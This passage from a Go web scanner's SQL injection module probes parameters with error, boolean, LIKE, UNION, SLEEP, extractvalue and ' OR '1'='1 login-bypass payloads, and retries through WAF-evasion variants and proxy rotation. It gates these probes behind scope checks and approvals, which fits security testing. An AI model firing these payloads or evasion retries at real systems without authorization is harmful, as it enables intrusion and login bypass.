			// skip above names the loss.
			return
		}
		out = append(out, cd)
		if opts.OnDeepCandidate != nil {
			opts.OnDeepCandidate(cd)
		}
	}
	for pi, pt := range points {
		if opts.Cancelled() {
			cells.finish()
			cells.remaining(refs[pi:], "cancelled: hunt stop/watchdog before this point was probed")
			break
		}
		if sent >= deepCap {
			stats.Capped = true
			cells.finish()
			cells.remaining(refs[pi:], fmt.Sprintf("budget-cap: sqli-deep cap %d reached before this point was probed", deepCap))
			skips = append(skips, fmt.Sprintf("sqli-deep: cap reached (%d) — remaining points not probed", deepCap))
			return out, stats, skips
		}
		cells.begin(pt.target, pt.param, pt.kind)
		// Baseline (benign value) for the error + boolean
		// contrast, and its timing for the time test.
		base, baseDur := sqliDeepSend(c, scope, pt, sqliBaselineValue(pt), approved)
		if base == nil {
			baseFail++
			continue
		}
		cells.control(base.Status)
		confirmed := false
		dbms := "generic"
		candURL := pt.target
		if pt.kind == "query" {
			candURL = probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, "[PAYLOAD]")
		}
		// WAF-aware probe (Resilience Phase B): send a value,
		// and when the response is WAF-blocked, automatically
		// retry with the next bypass variant (within the
		// Session's bounds) instead of giving up. This
		// replaces the old error-method-only encoding ladder:
		// the same two encodings are still first (the
		// runner's own sqliEncode), then a browser UA, then
		// a method swap — and a 429 retries the same delivery
		// with a backoff + proxy rotation. The working
		// variant is recorded in the proof so the reconfirm
		// replays it. A transport failure (nil response) is
		// not a WAF block, so it is not retried. The returned
		// duration is the FINAL send's own round-trip — the
		// backoff sleeps between retries are NOT counted
		// (the time method's signal is the DB sleep, not the
		// backoff).
		probe := func(val string) (*core.Result, waf.Variant, time.Duration) {
			// The caller's send() already consumed one budget
			// unit for the plain send (every call site gates
			// on send() before calling probe); the closure
			// consumes a unit only for each bypass RETRY, so
			// the budget accounting matches the pre-Phase-B
			// ladder exactly (one unit per request sent).
			first := true
			var dur time.Duration
			res, v := wafProbe(wafSess, pt.target+"?"+pt.param, pt.kind, func(vv waf.Variant) (*core.Result, bool) {
				if opts.Cancelled() {
					return nil, false
				}
				if !first {
					if !send() {
						return nil, false
					}
				}
				first = false
				r, d := sqliDeepSendVariant(c, scope, pt, val, vv, approved)
				dur = d
				return r, true
			})
			return res, v, dur
		}
		// NEXT133 adaptive ladder state is point ka hai:
		// error pool + boolean pair pool ek hi signal naksha
		// padhte hain (quote stripped -> numeric pair upar).
		// Challenge/rate-limit/ip-reputation par poora point
		// rukta hai -- boolean/union/time/login bhi nahi.
		lsig := baselineSignal(base)
		ladderStopped := false
		ladderWhy := ""
		rung := 0
		// NEXT140(a) completeness tracking: applicable set
		// kind/context/gate se; inapplicable expected set me
		// aata hi nahi (union header/cookie nahi, LIKE sirf
		// query, login-bypass sirf login-hinted post-form,
		// time sirf jab sqliSleepPair ok de).
		loginApplicable := pt.kind == "post-form" &&
			(strings.Contains(strings.ToLower(pt.page), "login") || strings.Contains(strings.ToLower(pt.action), "login"))
		applicable := []string{"error", "boolean"}
		if pt.kind == "query" {
			applicable = append(applicable, "boolean-like")
		}
		if pt.kind != "header" && pt.kind != "cookie" {
			applicable = append(applicable, "union")
		}
		if _, _, ok := sqliSleepPair("generic"); ok {
			applicable = append(applicable, "time")
		}
		if loginApplicable {
			applicable = append(applicable, "login-bypass")
		}
		done := map[string]bool{}
		incompleteWhy := map[string]string{}
		markDone := func(m string) { done[m] = true; cells.methodDone(m) }
		markCandidate := func(m, sig string) { done[m] = true; cells.candidate(m, sig) }
		markIncomplete := func(m, why string) {
			if incompleteWhy[m] == "" {
				incompleteWhy[m] = why
			}
		}
		capWhy := func() string {
			if opts.Cancelled() {
				return "cancelled mid-method"
			}
			return "budget-cap mid-method"
		}
		emitProfileObservation(opts, pt.target, pt.param, pt.kind, "baseline", base, lsig)
		// (1) Error-based (+ DBMS fingerprint + MySQL extraction),
		// adaptive ladder order: pool wahi 3, volume wahi.
		errLadder := NewLadderQueue("sqli", ladderCandidatesFor("sqli", errorPayloads), len(errorPayloads))
		errAnswered := 0
		for {
			if confirmed || ladderStopped {
				break
			}
			candL, reasonL, okL := errLadder.Next(lsig)
			if !okL {
				if stopped, why := errLadder.Stopped(); stopped {
					ladderStopped = true
					ladderWhy = why
					cells.degraded("ladder-stop: " + why)
					markIncomplete("error", "ladder-stop: "+why)
					skips = append(skips, "sqli-deep: ladder-stop "+pt.target+" ("+pt.param+"): "+why)
				}
				break
			}
			if !send() {
				markIncomplete("error", capWhy())
				break
			}
			val := candL.Text
			rung++
			t0 := time.Now()
			res, variant, _ := probe(val)
			proof := deepProofRef("sqli", val, pt.param, pt.kind, "scenario=error")
			if tok := sqliProofVariant(variant); tok != "" {
				proof += " " + tok
			}
			emitProbe(t0, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, val), res)
			hit, sig := false, ""
			if res != nil {
				hit, sig = a05inj.DetectSQLiError(base.Body, res.Body)
			}
			outSig := deriveLadderSignal(base, res, val)
			if hit {
				outSig.DBMSHint = sqliFingerprint(sig)
				outSig.Oracle = "verbose-db"
			}
			outcome := ladderOutcome(res, hit)
			emitLadderRung(opts, "sqli-deep", "sqli", pt.target, pt.param, pt.kind, rung, lsig, candL, reasonL, outcome, outSig)
			emitProfileObservation(opts, pt.target, pt.param, pt.kind, "probe", res, outSig)
			errLadder.Feedback(candL, outcome)
			lsig = mergeLadderSignal(lsig, outSig)
			if strings.HasPrefix(outcome, "blocked-") {
				ladderStopped = true
				ladderWhy = outcome
			}
			if res == nil {
				continue
			}
			errAnswered++
			if hit {
				dbms = sqliFingerprint(sig)
				stats.DBMS = dbms
				// MySQL extraction: ask for a FIXED MARKER in
				// the error text — never database()/version()/
				// user tables. A marker in the error proves the
				// query result flows back, not just the error.
				extractNote := ""
				// Batch 7 gate: extraction reads data out via
				// the error text (sqli:extract, Read/write), so
				// it pauses for confirmation before it sends.
				extractGate := gate.DecisionAllowOnce
				if dbms == "mysql" {
					method := "GET"
					if pt.kind == "post-form" || pt.kind == "post-json" {
						method = "POST"
					}
					extractGate = consultGate(opts, gate.NewCard("sqli", "extract", method, pt.target, pt.param, "magic:sqli", "' AND extractvalue(1,concat(0x7e,'SHIKARI_EXTRACT_7x9'))-- ", "reads data out via extractvalue error text", inScopePack(scope, pt.target)))
					if extractGate == gate.DecisionDeny {
						skips = append(skips, "sqli-deep: extract probe for "+pt.target+" ("+pt.param+"): "+GateDeniedReason)
					}
					if extractGate == gate.DecisionDenyStop {
						// NEXT140(a): current cell candidate hi
						// band hoga (tracker precedence), bache
						// point not-tested approve-gate wajah.
						markCandidate("error", "DB error signature in probe response, absent in baseline (DBMS "+dbms+")")
						cells.finish()
						cells.remaining(refs[pi+1:], "approve-gate: gate stopped the runner before this point was probed")
						skips = append(skips, "sqli-deep: "+GateStoppedReason)
						return out, stats, skips
					}
				}
				if dbms == "mysql" && extractGate.Allowed() && send() {
					ext := "' AND extractvalue(1,concat(0x7e,'SHIKARI_EXTRACT_7x9'))-- "
					// Replay the error hit's working delivery
					// (Phase B): if the error confirmed via a
					// bypass variant, the extract uses the same
					// variant, or it would 403 and miss the
					// extraction note.
					resExt, _ := sqliDeepSendVariant(c, scope, pt, ext, variant, approved)
					if resExt != nil && strings.Contains(resExt.Body, "SHIKARI_EXTRACT_7x9") && !strings.Contains(base.Body, "SHIKARI_EXTRACT_7x9") {
						extractNote = " + extractvalue returned the fixed marker in the error text"
						stats.ExtractHits++
					}
				}
				confirmed = true
				markCandidate("error", "DB error signature in probe response, absent in baseline (DBMS "+dbms+")")
				stats.ErrorHits++
				n++
				emit(cand(mkID("SQLI", n), "inj_sqli",
					"SQL error disclosed: DB error signature appears after the probe (candidate)",
					candURL, "Medium", "Low", "OWASP:2025 A03", "CWE-89",
					fmt.Sprintf("%s | %s (%s) | DB error signature %q in the probe response, absent in the baseline (DBMS %s).%s Error disclosure is not confirmed injection: confirm with a second probe before reporting.",
						proof, pt.param, pt.kind, sig, dbms, extractNote)))
			}
		}
		if !confirmed {
			if errAnswered == len(errorPayloads) {
				markDone("error")
			} else {
				markIncomplete("error", fmt.Sprintf("error pool incomplete: %d/%d payload answered", errAnswered, len(errorPayloads)))
			}
		}
		// (2) Boolean-based: TRUE matches the baseline, FALSE
		// does not. Both must hold — a TRUE that differs means
		// the param is not a plain injection point, and a FALSE
		// that matches means the condition is not evaluated.
		// NEXT133: boolean pair pool bhi ladder par -- error
		// rung ka signal (stripped quote) kram tay karta hai,
		// family clean nikli to demote. Volume wahi 4 pair.
		boolLadder := NewLadderQueue("sqli", sqliBoolLadderCandidates(boolPairs), len(boolPairs))
		boolPairsDone := 0
		for {
			if confirmed || ladderStopped {
				break
			}
			candL, reasonL, okL := boolLadder.Next(lsig)
			if !okL {
				if stopped, why := boolLadder.Stopped(); stopped {
					ladderStopped = true
					ladderWhy = why
					cells.degraded("ladder-stop: " + why)
					markIncomplete("boolean", "ladder-stop: "+why)
					skips = append(skips, "sqli-deep: ladder-stop "+pt.target+" ("+pt.param+"): "+why)
				}
				break
			}
			if !send() {
				markIncomplete("boolean", capWhy())
				break
			}
			pair := boolPairs[candL.Index]
			rung++
			tTrue := time.Now()
			resTrue, variantT, _ := probe(pair[0])
			proofT := deepProofRef("sqli", pair[0], pt.param, pt.kind, "scenario=boolean")
			if tok := sqliProofVariant(variantT); tok != "" {
				proofT += " " + tok
			}
			emitProbe(tTrue, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, pair[0]), resTrue)
			// NEXT133 rung record har raaste par: pair ek rung
			// hai, natija dono side ke baad tay hota hai.
			recordBoolRung := func(res *core.Result, hit bool) {
				outSig := deriveLadderSignal(base, res, pair[0])
				outcome := ladderOutcome(res, hit)
				emitLadderRung(opts, "sqli-deep", "sqli", pt.target, pt.param, pt.kind, rung, lsig, candL, reasonL, outcome, outSig)
				boolLadder.Feedback(candL, outcome)
				lsig = mergeLadderSignal(lsig, outSig)
				if strings.HasPrefix(outcome, "blocked-") {
					ladderStopped = true
					ladderWhy = outcome
				}
			}
			if resTrue == nil {
				// Pair-probe invariant: ek arm nil = method
				// adhoora, na candidate na clean.
				markIncomplete("boolean", "transport failure on TRUE arm; pair incomplete")
				recordBoolRung(nil, false)
				continue
			}
			if !send() {
				markIncomplete("boolean", capWhy()+" on FALSE arm; pair incomplete")
				recordBoolRung(resTrue, false)
				break
			}
			tFalse := time.Now()
			resFalse, _, _ := probe(pair[1])
			emitProbe(tFalse, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, pair[1]), resFalse)
			if resFalse == nil {
				markIncomplete("boolean", "transport failure on FALSE arm; pair incomplete")
				recordBoolRung(nil, false)
				continue
			}
			boolPairsDone++
			boolHit := sqliBodySimilar(base, resTrue) && !sqliBodySimilar(base, resFalse) &&
				waf.Detect(resTrue) == waf.SignalNotBlocked && waf.Detect(resFalse) == waf.SignalNotBlocked
			recordBoolRung(resFalse, boolHit)
			// Both sides must be real app responses, not WAF
			// blocks: a FALSE that "differs" only because the
			// WAF 403'd it is not a boolean hit (the LIKE
			// method already requires 200s; this is the same
			// guard for the plain pair). The probe retries a
			// blocked FALSE, so a still-blocked FALSE is the
			// WAF, not the condition.
			if boolHit {
				confirmed = true
				markCandidate("boolean", "TRUE matches baseline, FALSE differs")
				stats.BoolHits++
				n++
				emit(cand(mkID("SQLI", n), "inj_sqli",
					"Boolean-based SQL injection: TRUE condition returns the normal page, FALSE returns a different page (candidate)",
					candURL, "Medium", "Medium", "OWASP:2025 A03", "CWE-89",
					fmt.Sprintf("%s | %s (%s) | TRUE %q matches baseline (status %d, len %d), FALSE %q differs (status %d, len %d). Confirm with a second boolean pair before reporting.",
						proofT, pt.param, pt.kind, pair[0], resTrue.Status, resTrue.BodyLength, pair[1], resFalse.Status, resFalse.BodyLength)))
			}
		}
		if !confirmed && boolPairsDone == len(boolPairs) {
			markDone("boolean")
		} else if !confirmed {
			markIncomplete("boolean", fmt.Sprintf("boolean pairs incomplete: %d/%d pair both arms answered", boolPairsDone, len(boolPairs)))
		}
		// (2b) LIKE-context boolean: a search-style point is a
		// LIKE '%<input>%' context, where the equality pairs
		// cannot fire (the trailing % lands inside the
		// comparison). Close the LIKE, test the condition, and
		// re-open it. TRUE returns all rows, FALSE none - so
		// the test is TRUE vs FALSE, not TRUE vs baseline.
		// Query points only; the pair is same-length by
		// construction (it differs in one digit only).
		if !confirmed && !ladderStopped && pt.kind == "query" {
			likeTrue := "' AND '1'='1' AND '%'='"
			likeFalse := "' AND '1'='2' AND '%'='"
			if !send() {
				markIncomplete("boolean-like", capWhy())
			} else {
				tTrue := time.Now()
				resTrue, variantT, _ := probe(likeTrue)
				proofT := deepProofRef("sqli", likeTrue, pt.param, pt.kind, "scenario=boolean")
				if tok := sqliProofVariant(variantT); tok != "" {
					proofT += " " + tok
				}
				emitProbe(tTrue, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, likeTrue), resTrue)
				if resTrue == nil {
					markIncomplete("boolean-like", "transport failure on TRUE arm; pair incomplete")
				} else if !send() {
					markIncomplete("boolean-like", capWhy()+" on FALSE arm; pair incomplete")
				} else {
					tFalse := time.Now()
					resFalse, _, _ := probe(likeFalse)
					emitProbe(tFalse, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, likeFalse), resFalse)
					if resFalse == nil {
						markIncomplete("boolean-like", "transport failure on FALSE arm; pair incomplete")
					} else {
						markDone("boolean-like")
						hitT, _ := a05inj.DetectSQLiError(base.Body, resTrue.Body)
						hitF, _ := a05inj.DetectSQLiError(base.Body, resFalse.Body)
						if resTrue.Status == 200 && resFalse.Status == 200 && !hitT && !hitF && !sqliBodySimilar(resTrue, resFalse) {
							confirmed = true
							markCandidate("boolean-like", "LIKE-context TRUE returns rows, FALSE returns none")
							stats.BoolHits++
							n++
							emit(cand(mkID("SQLI", n), "inj_sqli",
								"Boolean-based SQL injection (LIKE context): TRUE condition returns rows, FALSE returns none (candidate)",
								candURL, "Medium", "Medium", "OWASP:2025 A03", "CWE-89",
								fmt.Sprintf("%s | %s (%s) | LIKE-context TRUE %q (status %d, len %d) differs from FALSE %q (status %d, len %d). Confirm with a second boolean pair before reporting.",
									proofT, pt.param, pt.kind, likeTrue, resTrue.Status, resTrue.BodyLength, likeFalse, resFalse.Status, resFalse.BodyLength)))
						}
					}
				}
			}
		}
		// (3) UNION-based: only when error + boolean both miss,
		// and only on query/form/JSON points — a header or
		// cookie value is never a SELECT column list, and the
		// ORDER BY scan is the most expensive method (up to 20
		// probes). ORDER BY finds the column count (the first n
		// that errors), then UNION SELECT returns the fixed marker
		// in the body. String context first, numeric second.
		if !confirmed && !ladderStopped && pt.kind != "header" && pt.kind != "cookie" {
			cols, unionCtx := 0, ""
			unionScanComplete := true
			for _, ctx := range []string{"'", "1"} {
				if cols > 0 {
					break
				}
				var prev *core.Result
				for ord := 1; ord <= 10; ord++ {
					if !send() {
						unionScanComplete = false
						markIncomplete("union", capWhy()+" during ORDER BY scan")
						break
					}
					val := fmt.Sprintf("%s ORDER BY %d-- ", ctx, ord)
					t0 := time.Now()
					res, _, _ := probe(val)
					emitProbe(t0, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, val), res)
					if res == nil {
						unionScanComplete = false
						markIncomplete("union", "transport failure during ORDER BY scan")
						continue
					}
					if hit, _ := a05inj.DetectSQLiError(base.Body, res.Body); hit {
						cols, unionCtx = ord-1, ctx
						break
					}
					// Differential fallback: the app swallows DB
					// errors, so no signature ever fires. Valid
					// ords return the same set; the first ord
					// whose response changes sharply from the
					// previous ord is past the column count.
					if prev != nil && !sqliBodySimilar(prev, res) {
						cols, unionCtx = ord-1, ctx
						break
					}
					prev = res
				}
			}
			if cols > 0 && !send() {
				markIncomplete("union", capWhy()+" before UNION probe")
			} else if cols > 0 {
				nulls := ""
				for i := 1; i < cols; i++ {
					nulls += ",NULL"
				}
				val := fmt.Sprintf("%s UNION SELECT '%s'%s-- ", unionCtx, unionMarker, nulls)
				t0 := time.Now()
				res, variant, _ := probe(val)
				proof := deepProofRef("sqli", val, pt.param, pt.kind, fmt.Sprintf("scenario=union columns=%d", cols))
				if tok := sqliProofVariant(variant); tok != "" {
					proof += " " + tok
				}
				emitProbe(t0, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, val), res)
				if res == nil {
					markIncomplete("union", "transport failure on UNION probe")
				} else if unionScanComplete {
					markDone("union")
				}
				if res != nil && strings.Contains(res.Body, unionMarker) && !strings.Contains(base.Body, unionMarker) {
					confirmed = true
					markCandidate("union", "UNION SELECT returned fixed marker, absent in baseline")
					stats.UnionHits++
					n++
					emit(cand(mkID("SQLI", n), "inj_sqli",
						"UNION-based SQL injection: UNION SELECT returns the fixed marker in the response (candidate)",
						candURL, "Medium", "Medium", "OWASP:2025 A03", "CWE-89",
						fmt.Sprintf("%s | %s (%s) | UNION SELECT with %d columns returned the marker %q in the body. Confirm the column count before reporting.",
							proof, pt.param, pt.kind, cols, unionMarker)))
				}
			}
		}
		if !confirmed && !ladderStopped && pt.kind != "header" && pt.kind != "cookie" && !done["union"] && incompleteWhy["union"] == "" {
			markDone("union")
		}
		// (4) Time-based: TRUE/FALSE sleep pair per DBMS, only
		// when error + boolean + UNION miss. The delay must
		// follow the sleep argument (SLEEP(5) slow, SLEEP(0)
		// fast) — a single slow response is not proof. SQLite
		// and Oracle have no sleep probe here.
		if !confirmed && !ladderStopped {
			sleep, control, ok := sqliSleepPair(dbms)
			if ok && !send() {
				markIncomplete("time", capWhy())
			} else if ok {
				t0 := time.Now()
				resSlow, variant, durSlow := probe(sleep)
				proof := deepProofRef("sqli", sleep, pt.param, pt.kind, "scenario=time dbms="+dbms)
				if tok := sqliProofVariant(variant); tok != "" {
					proof += " " + tok
				}
				emitProbe(t0, "sqli-deep", pt.param, "magic:sqli", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, sleep), resSlow)
				if resSlow == nil {
					markIncomplete("time", "transport failure on SLEEP arm; pair incomplete")
				} else if !send() {
					markIncomplete("time", capWhy()+" on SLEEP(0) control arm; pair incomplete")
				} else {
					resFast, _, durFast := probe(control)
					if resFast == nil {
						markIncomplete("time", "transport failure on SLEEP(0) control arm; pair incomplete")
					} else {
						markDone("time")
					}
					if resFast != nil && durSlow > 4*time.Second && durFast < 2*time.Second && baseDur < 2*time.Second {
						confirmed = true
						markCandidate("time", "SLEEP payload slow, SLEEP(0) control fast, baseline fast")
						stats.TimeHits++
						n++
						emit(cand(mkID("SQLI", n), "inj_sqli",
							"Time-based SQL injection: SLEEP payload delays the response past 4s while the SLEEP(0) control answers fast (candidate)",
							candURL, "Medium", "Medium", "OWASP:2025 A03", "CWE-89",
							fmt.Sprintf("%s | %s (%s) | SLEEP payload took %v, SLEEP(0) control %v, baseline %v. Confirm with a second timing run before reporting.",
								proof, pt.param, pt.kind, durSlow, durFast, baseDur)))
					}
				}
			}
		}
		// (5) Login-bypass: auth-hinted POST forms only. The
		// full form is sent (sibling fields benign); the probe
		// is a classic `' OR '1'='1` in the target field.
		// Confirmation is a session/redirect change — the
		// probe leaves the login page (302 away from login) or
		// gains a session cookie the baseline did not get —
		// never a bare 200. PostForm does not follow redirects,
		// so the 302 + Location + Set-Cookie are visible.
		// Batch 7 gate: login-bypass submits the auth form
		// with an injection payload (sqli:login-bypass,
		// Read/write). Deny skips it for this point; Deny+stop
		// stops the runner.
		bypassGate := gate.DecisionAllowOnce
		if !confirmed && !ladderStopped && loginApplicable {
			bypassGate = consultGate(opts, gate.NewCard("sqli", "login-bypass", "POST", pt.target, pt.param, "magic:sqli", "' OR '1'='1", "submits the login form with an injection payload", inScopePack(scope, pt.target)))
			if bypassGate == gate.DecisionDeny {
				markIncomplete("login-bypass", "approve-gate: login-bypass denied for this point; sqli cell partial")
				skips = append(skips, "sqli-deep: login-bypass probe for "+pt.target+" ("+pt.param+"): "+GateDeniedReason)
			}
			if bypassGate == gate.DecisionDenyStop {
				cells.degraded("incomplete: login-bypass approve-gate: gate stopped the runner; partial coverage is not proven-clean")
				cells.finish()
				cells.remaining(refs[pi+1:], "approve-gate: gate stopped the runner before this point was probed")
				skips = append(skips, "sqli-deep: "+GateStoppedReason)
				return out, stats, skips
			}
		}
		if !confirmed && !ladderStopped && bypassGate.Allowed() && loginApplicable {
			if !send() {
				markIncomplete("login-bypass", capWhy())
			} else {
				baseB, _ := sqliDeepSendForm(c, scope, pt, BaselineMarker, approved)
				if baseB == nil {
					markIncomplete("login-bypass", "transport failure on form baseline")
				} else if !send() {
					markIncomplete("login-bypass", capWhy()+" before bypass payload")
				} else {
					val := "' OR '1'='1"
					// Resilience Phase C C4a (§4.2): the login
					// POST goes through the shared wafProbe
					// loop (the same Session + shared hunt
					// budget as the other methods — no second
					// Session, no separate login budget, §4.4).
					// The point key carries the "login:"
					// prefix, so the Session never offers a
					// method variant here (a login POST must
					// never be re-sent as a GET); the variant
					// set is exactly 2 encoding + 1 header =
					// 3, the per-point bound. The gate above
					// still runs FIRST — WAF bypass never
					// bypasses the gate. The first send is the
					// plain full form (today's behaviour); each
					// bypass retry consumes one send() unit,
					// like the probe closure above.
					loginKey := "login:" + pt.action + ":" + pt.param
					first := true
					res, variant := wafProbe(wafSess, loginKey, "post-form", func(vv waf.Variant) (*core.Result, bool) {
						if !first {
							if !send() {
								return nil, false
							}
						}
						first = false
						r, _ := sqliDeepLoginSend(c, scope, pt, val, vv, approved)
						return r, true
					})
					if res == nil {
						markIncomplete("login-bypass", "transport failure on bypass payload")
					} else {
						markDone("login-bypass")
						loc := res.Headers.Get("Location")
						baseLoc := baseB.Headers.Get("Location")
						away := (res.Status == 302 || res.Status == 303) && loc != "" && !strings.Contains(strings.ToLower(loc), "login") && loc != baseLoc
						newCookie := len(res.Headers.Values("Set-Cookie")) > len(baseB.Headers.Values("Set-Cookie"))
						if away || newCookie {
							// Resilience Phase C C4a (§4.3):
							// the session-establishment GET
							// verifies the session BEFORE the
							// candidate is emitted. not-auth
							// rejects the candidate (skip note
							// only — the POST's "away" was a
							// redirect loop / fake away);
							// authenticated and inconclusive
							// both emit, severity unchanged.
							sessionVerdict, sessionNote := sqliDeepSessionCheck(c, pt, res, wafSess.Sleep, opts.WAFTargetType)
							if sessionVerdict == "not-auth" {
								skips = append(skips, "sqli-deep: login-bypass for "+pt.target+" ("+pt.param+"): login-bypass: session GET shows login form again — not authenticated")
							} else {
								confirmed = true
								markCandidate("login-bypass", "bypass payload left login page / gained session vs baseline form")
								stats.BypassHits++
								n++
								proof := deepProofRef("sqli", val, pt.param, pt.kind, "scenario=login-bypass fields="+strings.Join(pt.fields, ","))
								if tok := sqliProofVariant(variant); tok != "" {
									proof += " " + tok
								}
								// The proof token names the
								// session result "confirmed" /
								// "inconclusive" (§4.3) — the
								// internal verdict is
								// "authenticated" for the
								// confirmed case.
								sessionTok := sessionVerdict
								if sessionTok == "authenticated" {
									sessionTok = "confirmed"
								}
								proof += " session=" + sessionTok
								emit(cand(mkID("SQLI", n), "inj_sqli",
									"SQL login bypass: the auth form accepts the bypass payload and leaves the login page (candidate)",
									candURL, "High", "Medium", "OWASP:2025 A07", "CWE-89",
									fmt.Sprintf("%s | %s (%s) | bypass payload moved the login from status %d (Location %q) to status %d (Location %q, %d Set-Cookie vs baseline %d). %s",
										proof, pt.param, pt.kind, baseB.Status, baseLoc, res.Status, loc, len(res.Headers.Values("Set-Cookie")), len(baseB.Headers.Values("Set-Cookie")), sessionNote)))
							}
						}
					}
				}
			}
		}
		// NEXT140(a) completeness guard: candidate nahi +
		// applicable method adhoora = degraded incomplete.
		if !confirmed {
			var missing []string
			for _, m := range applicable {
				if done[m] {
					continue
				}
				why := incompleteWhy[m]
				if why == "" && ladderStopped {
					why = "ladder-stop: " + ladderWhy
				}
				if why == "" {
					why = "not attempted"
				}
				missing = append(missing, m+" "+why)
			}
			if len(missing) > 0 {
				cells.degraded("incomplete: " + strings.Join(missing, "; ") + "; partial coverage is not proven-clean")
			}
		}
		if stats.Capped {
			cells.finish()
			cells.remaining(refs[pi+1:], fmt.Sprintf("budget-cap: sqli-deep cap %d reached before this point was probed", deepCap))
			skips = append(skips, fmt.Sprintf("sqli-deep: cap reached (%d) — remaining points not probed", deepCap))
			return out, stats, skips
		}
	}
	cells.finish()
	if baseFail > 0 {
		skips = append(skips, baselineFailSkip("sqli-deep", baseFail, len(points)))
	}
	return out, stats, skips
}

// ReconfirmSQLIDeep replays an inj_sqli deep-runner candidate from its
// proof tokens (plan/89): the runner's proofs carry hand-built values
// (`'`, `1 AND 1=1`, SLEEP), not magic payloads, so the generic
// magic-hash reconfirm cannot load them ("magic payload unloadable"
// — the twin proof-88 gate lost EV-SQLI-001 to exactly that). This
// replays the exact scenario the runner used — error, boolean,
// union, time or login-bypass — against a fresh baseline and
// confirms only if the signal reproduces. POST points are replayed
// with the same single-field body the runner sent (the full form
// only for login-bypass, whose proof carries the fields list).
// Header points replay with the recorded header name; cookie
// points replay with just the named cookie (the session cookie
// value is never written into a proof, so the reconfirm cannot
// rebuild the full session — the baseline is the same cookie with
// an empty value).
func ReconfirmSQLIDeep(c *core.Client, cd core.Candidate) (bool, string) {
	param := proofField(cd.Proof, "param=")
	kind := proofField(cd.Proof, "kind=")
	scenario := proofField(cd.Proof, "scenario=")
	if param == "" || kind == "" || scenario == "" {
		return false, "no param/kind/scenario in proof — cannot reconfirm"
	}
	target := stripQuery(cd.URL)
	pt := sqliDeepPoint{target: target, param: param, kind: kind, action: target, page: target}
	if kind == "header" {
		pt.header = strings.TrimPrefix(param, "header:")
	}
	if kind == "cookie" {
		pt.cookies = "" // probe sends only the named cookie
	}
	if f := proofField(cd.Proof, "fields="); f != "" {
		pt.fields = strings.Split(f, ",")
	}
	// The bypass ladder's working encoding, if the runner
	// recorded one — the replay must use the same encoding.
	enc := proofField(cd.Proof, "encoding=")
	applyEnc := func(v string) string {
		if enc == "" || enc == "plain" {
			return v
		}
		return sqliEncode(v, enc)
	}
	// The bypass variant the runner recorded (Phase B):
	// "bypass=<id>" for a header/method variant — the replay
	// must use the same delivery. An unknown id replays as a
	// plain send (VariantByID returns the zero Variant).
	bypass := waf.VariantByID(proofField(cd.Proof, "bypass="))
	send := func(v string) (*core.Result, time.Duration) {
		res, dur := sqliDeepSendVariant(c, c.Scope, pt, v, bypass, true)
		return res, dur
	}
	base, baseDur := send(sqliBaselineValue(pt))
	if base == nil {
		return false, "baseline re-fetch failed"
	}
	switch scenario {
	case "error":
		// Same list as the runner's errorPayloads.
		for _, val := range []string{"'", "\"", "' OR '1'='1"} {
			res, _ := send(applyEnc(val))
			if res == nil {
				continue
			}
			if hit, sig := a05inj.DetectSQLiError(base.Body, res.Body); hit {
				return true, fmt.Sprintf("reproduced: DB error signature %q again", sig)
			}
		}
		return false, "no DB error signature on re-probe"
	case "boolean":
		// Same pairs as the runner's boolPairs.
		for _, pair := range [][2]string{{"1 AND 1=1", "1 AND 1=2"}, {"' AND '1'='1", "' AND '1'='2"}, {"1 AND 5*5=25", "1 AND 5*5=24"}, {"' AND 5*5=25-- ", "' AND 5*5=24-- "}, {"' AND '1'='1' AND '%'='", "' AND '1'='2' AND '%'='"}} {
			resTrue, _ := send(pair[0])
			resFalse, _ := send(pair[1])
			if resTrue == nil || resFalse == nil {
				continue
			}
			// Both sides must be real app responses, not WAF
			// blocks (Phase B — the same guard as the runner:
			// a FALSE that "differs" only because the WAF
			// 403'd it is not a reproduction).
			if sqliBodySimilar(base, resTrue) && !sqliBodySimilar(base, resFalse) &&
				waf.Detect(resTrue) == waf.SignalNotBlocked && waf.Detect(resFalse) == waf.SignalNotBlocked {
				return true, "reproduced: TRUE matches baseline, FALSE differs"
			}
			// LIKE-context reproduction: TRUE and FALSE differ
			// from each other (TRUE returns rows, FALSE none),
			// with no error signature in either response.
			hitT, _ := a05inj.DetectSQLiError(base.Body, resTrue.Body)
			hitF, _ := a05inj.DetectSQLiError(base.Body, resFalse.Body)
			if resTrue.Status == 200 && resFalse.Status == 200 && !hitT && !hitF && !sqliBodySimilar(resTrue, resFalse) {
				return true, "reproduced: TRUE differs from FALSE (LIKE context)"
			}
		}
		return false, "no boolean TRUE/FALSE contrast on re-probe"
	case "union":
		// Recompute the column count the same way the runner
		// did, then replay the UNION marker probe. The count
		// must match the proof's columns= token.
		want := proofField(cd.Proof, "columns=")
		cols, unionCtx := 0, ""
		for _, ctx := range []string{"'", "1"} {
			if cols > 0 {
				break
			}
			var prev *core.Result
			for ord := 1; ord <= 10; ord++ {
				val := fmt.Sprintf("%s ORDER BY %d-- ", ctx, ord)
				res, _ := send(val)
				if res == nil {
					continue
				}
				if hit, _ := a05inj.DetectSQLiError(base.Body, res.Body); hit {
					cols, unionCtx = ord-1, ctx
					break
				}
				// Differential fallback, same as the runner.
				if prev != nil && !sqliBodySimilar(prev, res) {
					cols, unionCtx = ord-1, ctx
					break
				}
				prev = res
			}
		}
		if cols == 0 {
			return false, "column count not reproducible on re-probe"
		}
		if want != "" && fmt.Sprintf("%d", cols) != want {
			return false, fmt.Sprintf("column count moved: proof %s, re-probe %d", want, cols)
		}
		nulls := ""
		for i := 1; i < cols; i++ {
			nulls += ",NULL"
		}
		val := fmt.Sprintf("%s UNION SELECT '%s'%s-- ", unionCtx, "SHIKARI_UNION_7x9", nulls)
		res, _ := send(val)
